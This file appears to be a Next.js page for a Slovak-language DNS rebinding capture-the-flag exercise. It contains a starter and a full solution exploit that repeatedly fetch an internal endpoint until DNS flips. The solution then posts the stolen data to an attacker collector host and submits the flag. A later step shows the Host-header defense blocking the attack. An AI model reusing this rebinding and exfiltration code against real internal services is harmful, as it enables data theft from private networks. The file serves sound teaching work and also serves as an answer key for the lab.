'use client';

import { useEffect, useRef, useState } from 'react';

/*
 * INTERACTIVE DNS REBINDING EXERCISE
 * ----------------------------------
 * The student WRITES the exploit here (it runs in this page's real origin,
 * http://rebind.lab:8080), captures a FLAG from the internal service through
 * the DNS rebind, exfiltrates the loot, and finally switches hats to the
 * defender and proves the attack now fails with the Host-header defense on.
 */

const COLLECTOR_URL = 'http://collector.lab:9000/collect';

type LogKind = 'info' | 'good' | 'bad' | 'win' | 'code';
interface LogLine { t: string; msg: string; kind: LogKind; }

type TaskKey = 'rebind' | 'flag' | 'exfil' | 'defense';
const TASKS: { key: TaskKey; label: string }[] = [
  { key: 'rebind', label: 'Napíš a spusti exploit → zachyť rebind a prečítaj interné dáta' },
  { key: 'flag', label: 'Vytiahni a over FLAG z internej služby' },
  { key: 'exfil', label: 'Exfiltruj korisť na collector útočníka' },
  { key: 'defense', label: 'Staň sa obrancom: zapni obranu a spusti útok znova → 403' },
];

const STARTER = `// ═══ TVOJ EXPLOIT ═══  (beží v origine http://rebind.lab:8080)
//
// Máš k dispozícii tieto funkcie:
//   await arm()           – odpáli rebinding: DNS po pár sekundách
//                           preklopí rebind.lab z IP útočníka na IP internej služby
//   await sleep(ms)       – počkaj
//   log(sprava)           – vypíš do konzoly dole
//   fetch(url)            – bežný fetch (POZOR: /internal/secret je SAME-ORIGIN!)
//   exfiltrate(obj)       – pošli ukradnuté dáta na collector útočníka
//   submitFlag(retazec)   – odovzdaj FLAG na overenie
//
// CIEĽ: cez rebinding prečítaj /internal/secret z INTERNEJ služby,
//       vytiahni FLAG (pole data.flag) a exfiltruj celú korisť.
//
// Doplň miesta označené  // TODO

await arm();
log('Rebinding armed – čakám na preklopenie DNS...');

for (let i = 1; i <= 20; i++) {
  // TODO 1: urob SAME-ORIGIN request na internú cestu /internal/secret
  const res = await fetch('/internal/secret');

  // TODO 2: ak príde 403, obrana (validácia Host) ťa zablokovala – ukonči funkciu
  // if (res.status === 403) { log('403 – obrana je aktívna'); return; }

  const data = await res.json();
  log('pokus ' + i + ': source = ' + data.source);

  // TODO 3: zisti, či už hovoríš s INTERNOU službou a nie s útočníkom
  //         (porovnaj pole data.source so správnou hodnotou)
  // if (data.??? === '???') {
  //   TODO 4: máš korisť! exfiltruj ju a odovzdaj flag
  //   exfiltrate(data);
  //   submitFlag(data.???);
  //   return;
  // }

  await sleep(1500); // chvíľu počkaj – DNS sa medzitým preklopí
}

log('Rebind sa nestihol – skús spustiť znova.');`;

const SOLUTION = `// ═══ RIEŠENIE ═══
await arm();
log('Rebinding armed – čakám na preklopenie DNS...');

for (let i = 1; i <= 20; i++) {
  const res = await fetch('/internal/secret');

  if (res.status === 403) {
    log('403 – obrana (validácia Host) je aktívna, útok padol.');
    return;
  }

  const data = await res.json();
  log('pokus ' + i + ': source = ' + data.source);

  if (data.source === 'internal-service') {
    log('✅ REBIND! Čítam interné dáta cez same-origin request.');
    exfiltrate(data);
    submitFlag(data.flag);
    return;
  }

  await sleep(1500);
}

log('Rebind sa nestihol – skús spustiť znova.');`;

export default function Page() {
  const [code, setCode] = useState(STARTER);
  const [logs, setLogs] = useState<LogLine[]>([]);
  const [tasks, setTasks] = useState<Record<TaskKey, boolean>>({
    rebind: false, flag: false, exfil: false, defense: false,
  });
  const [loot, setLoot] = useState<any>(null);
  const [origin, setOrigin] = useState('');
  const [running, setRunning] = useState(false);
  const [defenseOn, setDefenseOn] = useState(false);
  const [flagInput, setFlagInput] = useState('');
  const [toast, setToast] = useState<{ msg: string; kind: LogKind } | null>(null);
  const defenseRef = useRef(false);
  const tasksRef = useRef(tasks);
  tasksRef.current = tasks;

  function addLog(msg: string, kind: LogKind = 'info') {
    const t = new Date().toLocaleTimeString();
    setLogs((p) => [{ t, msg, kind }, ...p].slice(0, 80));
  }
  function completeTask(key: TaskKey) {
    setTasks((prev) => {
      if (prev[key]) return prev;
      const nxt = { ...prev, [key]: true };
      try { localStorage.setItem('dnslab-tasks', JSON.stringify(nxt)); } catch {}
      return nxt;
    });
  }
  function flash(msg: string, kind: LogKind) {
    setToast({ msg, kind });
    setTimeout(() => setToast(null), 4000);
  }

  // Load persisted progress + current defense state.
  useEffect(() => {
    setOrigin(window.location.host);
    try {
      const saved = localStorage.getItem('dnslab-tasks');
      if (saved) setTasks(JSON.parse(saved));
    } catch {}
    refreshDefense();
    addLog('Cvičenie načítané. Napíš exploit vpravo a spusti ho.', 'info');
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, []);

  async function refreshDefense() {
    try {
      const r = await fetch('/api/defense', { cache: 'no-store' });
      const j = await r.json();
      setDefenseOn(!!j.enabled);
      defenseRef.current = !!j.enabled;
    } catch {}
  }

  // ---- helpers exposed to the student's code ----
  function sleep(ms: number) { return new Promise((res) => setTimeout(res, ms)); }

  async function arm() {
    try { await fetch('/api/arm', { method: 'POST' }); addLog('DNS armed: rebind naplánovaný.', 'info'); }
    catch { addLog('arm() zlyhalo (možno už prebieha).', 'bad'); }
  }

  async function exfiltrate(data: any) {
    try {
      await fetch(COLLECTOR_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(data),
      });
      addLog('Korisť exfiltrovaná na collector útočníka (collector.lab:9000).', 'win');
      completeTask('exfil');
    } catch (e: any) {
      addLog('Exfiltrácia zlyhala: ' + e.message, 'bad');
    }
  }

  async function submitFlag(flag: string) {
    const f = (flag ?? '').toString().trim();
    if (!f) { addLog('submitFlag(): prázdny flag.', 'bad'); return false; }
    try {
      const r = await fetch('/api/verify-flag', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ flag: f }),
      });
      const j = await r.json();
      if (j.correct) {
        addLog('🏁 ' + j.message, 'win');
        completeTask('flag');
        setFlagInput(f);
        flash('Správny flag! 🏁', 'win');
        return true;
      }
      addLog('❌ ' + (j.message || 'Nesprávny flag.'), 'bad');
      flash('Nesprávny flag', 'bad');
      return false;
    } catch (e: any) {
      addLog('Overenie flagu zlyhalo: ' + e.message, 'bad');
      return false;
    }
  }

  // Wrapped fetch: runs the student's real request, but observes the response
  // to /internal/secret so the task tracker reacts to genuine traffic.
  function labFetch(url: any, opts?: any): Promise<Response> {
    const p = window.fetch(url, { cache: 'no-store', ...(opts || {}) });
    const u = String(url);
    if (u.includes('/internal/secret')) {
      p.then(async (res) => {
        if (res.status === 403) {
          addLog('Interná služba vrátila 403 – Host validácia odmietla útočníkovu doménu.', 'bad');
          if (defenseRef.current) completeTask('defense');
          return;
        }
        try {
          const j = await res.clone().json();
          if (j && j.source === 'internal-service') {
            addLog('Rebind prebehol – same-origin request teraz číta INTERNÚ službu!', 'good');
            setLoot(j);
            completeTask('rebind');
          }
        } catch {}
      }).catch(() => {});
    }
    return p;
  }

  async function runExploit() {
    if (running) return;
    setRunning(true);
    addLog('▶ Spúšťam tvoj exploit...', 'code');
    try {
      const AsyncFunction = Object.getPrototypeOf(async function () {}).constructor as any;
      const fn = new AsyncFunction(
        'arm', 'sleep', 'log', 'fetch', 'exfiltrate', 'submitFlag', code,
      );
      await fn(arm, sleep, addLog, labFetch, exfiltrate, submitFlag);
      addLog('Exploit dobehol.', 'info');
    } catch (e: any) {
      addLog('CHYBA v tvojom kóde: ' + (e?.message || e), 'bad');
    } finally {
      setRunning(false);
    }
  }

  async function toggleDefense(next: boolean) {
    try {
      const r = await fetch('/api/defense', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ enabled: next }),
      });
      const j = await r.json();
      setDefenseOn(!!j.enabled);
      defenseRef.current = !!j.enabled;
      addLog(`Obrana (validácia Host) ${j.enabled ? 'ZAPNUTÁ' : 'VYPNUTÁ'}.`, j.enabled ? 'good' : 'info');
      if (j.enabled) flash('Obrana zapnutá – spusti útok znova 👇', 'good');
    } catch (e: any) {
      addLog('Prepnutie obrany zlyhalo: ' + e.message, 'bad');
    }
  }

  const done = Object.values(tasks).filter(Boolean).length;

  return (
    <div style={S.wrap}>
      <div style={S.inner}>
        <div style={S.header}>
          <div>
            <div style={S.h1}>DNS Rebinding — cvičenie</div>
            <div style={S.sub}>Napíš exploit, uloviť flag, potom si vymeň klobúk a zastav útok.</div>
          </div>
          <div style={S.progWrap}>
            <div style={S.progNum}>{done}/4</div>
            <div style={S.progLabel}>úloh</div>
          </div>
        </div>

        <div style={S.originBar}>
          origin stránky ostáva: <b style={{ color: '#7ee787' }}>http://{origin || '…'}</b>
          <span style={{ color: '#9aa7b8' }}> — nikdy sa nemení, a práve preto je prehliadač oklamaný.</span>
        </div>

        {/* TASKS */}
        <div style={S.card}>
          <div style={S.cardHead}>MISIA</div>
          {TASKS.map((t, i) => (
            <div key={t.key} style={S.taskRow}>
              <div style={{ ...S.check, ...(tasks[t.key] ? S.checkOn : {}) }}>
                {tasks[t.key] ? '✓' : i + 1}
              </div>
              <div style={{ color: tasks[t.key] ? '#7ee787' : '#c9d1d9', textDecoration: tasks[t.key] ? 'line-through' : 'none' }}>
                {t.label}
              </div>
            </div>
          ))}
        </div>

        <div style={S.grid}>
          {/* EDITOR */}
          <div style={S.card}>
            <div style={S.cardHead}>EXPLOIT (edituj a spusti)</div>
            <textarea
              value={code}
              onChange={(e) => setCode(e.target.value)}
              spellCheck={false}
              style={S.editor}
            />
            <div style={S.btnRow}>
              <button onClick={runExploit} disabled={running} style={{ ...S.btn, ...S.btnPrimary, opacity: running ? 0.6 : 1 }}>
                {running ? 'beží…' : '▶ Spusti exploit'}
              </button>
              <button onClick={() => setCode(SOLUTION)} style={S.btn}>Zobraz riešenie</button>
              <button onClick={() => setCode(STARTER)} style={S.btn}>Reset</button>
            </div>
            <div style={S.hint}>
              Nápoveda: pred rebindom vracia <code>/internal/secret</code> <code>{'{source:"attacker"}'}</code>,
              po rebinde <code>{'{source:"internal-service", flag:"…"}'}</code>.
            </div>
          </div>

          {/* CONSOLE */}
          <div style={S.card}>
            <div style={S.cardHead}>KONZOLA</div>
            <div style={S.logBox}>
              {logs.length === 0 && <div style={{ color: '#6e7681', fontSize: 12.5 }}>— zatiaľ prázdne —</div>}
              {logs.map((l, i) => (
                <div key={i} style={{ ...S.logLine, color: logColor(l.kind) }}>
                  <span style={{ color: '#6e7681' }}>{l.t}</span> {l.msg}
                </div>
              ))}
            </div>
          </div>
        </div>

        {/* FLAG + LOOT */}
        <div style={S.grid}>
          <div style={S.card}>
            <div style={S.cardHead}>FLAG</div>
            <div style={{ display: 'flex', gap: 8 }}>
              <input
                value={flagInput}
                onChange={(e) => setFlagInput(e.target.value)}
                placeholder="FLAG{...}"
                style={S.input}
              />
              <button onClick={() => submitFlag(flagInput)} style={{ ...S.btn, ...S.btnPrimary }}>Over</button>
            </div>
            <div style={S.hint}>
              Flag môžeš odovzdať priamo z kódu cez <code>submitFlag(data.flag)</code>, alebo ho sem vlož ručne.
            </div>
          </div>

          <div style={S.card}>
            <div style={S.cardHead}>KORISŤ</div>
            {loot ? (
              <pre style={S.pre}>{JSON.stringify(loot.secret ?? loot, null, 2)}</pre>
            ) : (
              <div style={{ color: '#6e7681', fontSize: 12.5 }}>— nič zatiaľ neukradnuté —</div>
            )}
          </div>
        </div>

        {/* DEFENDER */}
        <div style={{ ...S.card, borderColor: '#2f6f4f' }}>
          <div style={{ ...S.cardHead, color: '#7ee787' }}>KROK 4 — STAŇ SA OBRANCOM</div>
          <div style={{ fontSize: 13.5, lineHeight: 1.6, color: '#c9d1d9', marginBottom: 12 }}>
            Teraz si vymeň rolu. Interná služba vie overovať hlavičku <code>Host</code>: ak príde požiadavka
            s cudzím názvom (útočníkova doména <code>rebind.lab</code>), odmietne ju s <b>403</b>. Zapni obranu
            a <b>spusti svoj exploit znova</b> — tentoraz má padnúť.
          </div>
          <div style={S.defRow}>
            <button
              onClick={() => toggleDefense(!defenseOn)}
              style={{ ...S.btn, ...(defenseOn ? S.btnOn : S.btnOff) }}
            >
              {defenseOn ? '🛡️ Obrana ZAPNUTÁ — klikni na vypnutie' : 'Zapni obranu (validácia Host)'}
            </button>
            <span style={{ fontSize: 13, color: defenseOn ? '#7ee787' : '#9aa7b8' }}>
              DEFENSE_ENABLED = {String(defenseOn)}
            </span>
          </div>
        </div>

        {done === 4 && (
          <div style={S.win}>
            🎉 Hotovo! Uloviť flag cez DNS rebinding a následne útok zastaviť obranou — rozumieš celému reťazcu.
          </div>
        )}
      </div>

      {toast && (
        <div style={{ ...S.toast, borderColor: logColor(toast.kind), color: logColor(toast.kind) }}>
          {toast.msg}
        </div>
      )}
    </div>
  );
}

function logColor(k: LogKind) {
  return k === 'good' ? '#7ee787'
    : k === 'win' ? '#2ea043'
    : k === 'bad' ? '#ff7b72'
    : k === 'code' ? '#d2a8ff'
    : '#adbac7';
}

const mono = 'ui-monospace, SFMono-Regular, Menlo, Consolas, monospace';
const S: Record<string, any> = {
  wrap: { minHeight: '100vh', background: '#0d1117', color: '#e6edf3', fontFamily: mono, padding: '24px 16px' },
  inner: { maxWidth: 1040, margin: '0 auto', display: 'grid', gap: 14 },
  header: { display: 'flex', justifyContent: 'space-between', alignItems: 'center', gap: 16 },
  h1: { fontWeight: 800, fontSize: 22 },
  sub: { color: '#9aa7b8', fontSize: 13, marginTop: 2 },
  progWrap: { textAlign: 'center', border: '1px solid #30363d', borderRadius: 12, padding: '8px 16px', background: '#0f141b' },
  progNum: { fontSize: 22, fontWeight: 800, color: '#7ee787' },
  progLabel: { fontSize: 11, color: '#6e7681', textTransform: 'uppercase', letterSpacing: 1 },
  originBar: { fontSize: 13, background: '#0f141b', border: '1px solid #21262d', borderRadius: 8, padding: '10px 12px' },
  card: { background: '#0f141b', border: '1px solid #21262d', borderRadius: 12, padding: 14 },
  cardHead: { color: '#6e7681', fontSize: 11, textTransform: 'uppercase', letterSpacing: 1.2, marginBottom: 12, fontWeight: 700 },
  taskRow: { display: 'flex', gap: 12, alignItems: 'center', fontSize: 13.5, padding: '5px 0' },
  check: {
    width: 24, height: 24, borderRadius: 999, flexShrink: 0, border: '1px solid #30363d',
    display: 'flex', alignItems: 'center', justifyContent: 'center', fontWeight: 800, fontSize: 13, color: '#8b949e',
  },
  checkOn: { background: '#2ea043', borderColor: '#2ea043', color: '#fff' },
  grid: { display: 'grid', gridTemplateColumns: '1fr 1fr', gap: 14 },
  editor: {
    width: '100%', boxSizing: 'border-box', height: 340, resize: 'vertical',
    background: '#010409', color: '#c9d1d9', border: '1px solid #21262d', borderRadius: 8,
    padding: 12, fontFamily: mono, fontSize: 12.5, lineHeight: 1.55,
  },
  btnRow: { display: 'flex', gap: 8, marginTop: 10, flexWrap: 'wrap' },
  btn: {
    background: '#21262d', color: '#c9d1d9', border: '1px solid #30363d', borderRadius: 8,
    padding: '8px 14px', fontFamily: mono, fontSize: 13, fontWeight: 700, cursor: 'pointer',
  },
  btnPrimary: { background: '#238636', borderColor: '#2ea043', color: '#fff' },
  btnOn: { background: '#238636', borderColor: '#2ea043', color: '#fff' },
  btnOff: { background: '#21262d', borderColor: '#f0883e', color: '#f0883e' },
  hint: { marginTop: 10, fontSize: 12, color: '#8b949e', lineHeight: 1.55 },
  logBox: { background: '#010409', border: '1px solid #21262d', borderRadius: 8, padding: 12, height: 340, overflow: 'auto' },
  logLine: { fontSize: 12.5, lineHeight: 1.7 },
  input: {
    flex: 1, background: '#010409', color: '#c9d1d9', border: '1px solid #30363d', borderRadius: 8,
    padding: '8px 12px', fontFamily: mono, fontSize: 13,
  },
  pre: { margin: 0, padding: 12, fontSize: 12, lineHeight: 1.5, whiteSpace: 'pre-wrap', color: '#c8ffd0', background: '#071a0e', borderRadius: 8, maxHeight: 220, overflow: 'auto' },
  defRow: { display: 'flex', gap: 14, alignItems: 'center', flexWrap: 'wrap' },
  win: { border: '1px solid #2ea043', background: '#0b1f12', borderRadius: 12, padding: '16px 18px', fontSize: 15, fontWeight: 700, color: '#7ee787' },
  toast: {
    position: 'fixed', bottom: 24, left: '50%', transform: 'translateX(-50%)',
    background: '#161b22', border: '1px solid', borderRadius: 10, padding: '12px 20px',
    fontFamily: mono, fontSize: 14, fontWeight: 700, boxShadow: '0 8px 30px rgba(0,0,0,0.5)',
  },
};
